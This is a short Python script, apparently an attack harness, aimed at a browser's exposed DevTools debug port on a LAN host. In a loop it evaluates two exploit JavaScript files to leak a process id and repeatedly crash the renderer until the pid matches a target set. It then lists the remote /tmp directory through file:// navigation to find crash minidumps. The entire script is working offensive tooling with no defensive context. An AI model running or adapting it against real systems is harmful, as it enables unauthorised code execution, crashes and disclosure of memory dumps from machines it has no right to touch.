import subprocess, re, time, json, sys
targets={3401,3574,3883}
pidjs=open('/tmp/exploit_pidtid.js').read()
crashjs=open('/tmp/exploit_crash_udf.js').read()
def run(cmd, timeout=15):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    out=run("curl -s -m 2 http://192.168.9.96:9222/json")
    return 'webSocketDebuggerUrl' in out
def launch():
    run('timeout 15 python3 work/launch_peter.py >/dev/null 2>&1')
    for _ in range(5):
        time.sleep(1)
        if cdp_alive(): return True
    return False
def evalpid():
    out=run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"')
    m=re.search(r'ret=(\d+)', out)
    if not m: return None
    return int(m.group(1))>>16
def crash():
    run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_crash_udf.js)" >/dev/null 2>&1')
    time.sleep(1)
def list_tmp():
    out=run("timeout 15 node /tmp/cdp_nav_html.mjs 'file:///tmp/'")
    try:
        d=json.loads(out)
        return re.findall(r'addRow\("([^"]+)"', d['html'])
    except Exception:
        return []
for i in range(40):
    if not cdp_alive():
        launch()
    pid=evalpid()
    if pid is None:
        launch(); pid=evalpid()
    print('cycle',i,'pid',pid, flush=True)
    if pid in targets:
        print('HIT',pid, flush=True)
        crash()
        time.sleep(1)
        if not cdp_alive(): launch()
        names=list_tmp()
        print('minidumps:', [n for n in names if n.startswith('minidump-')], flush=True)
        break
    crash()
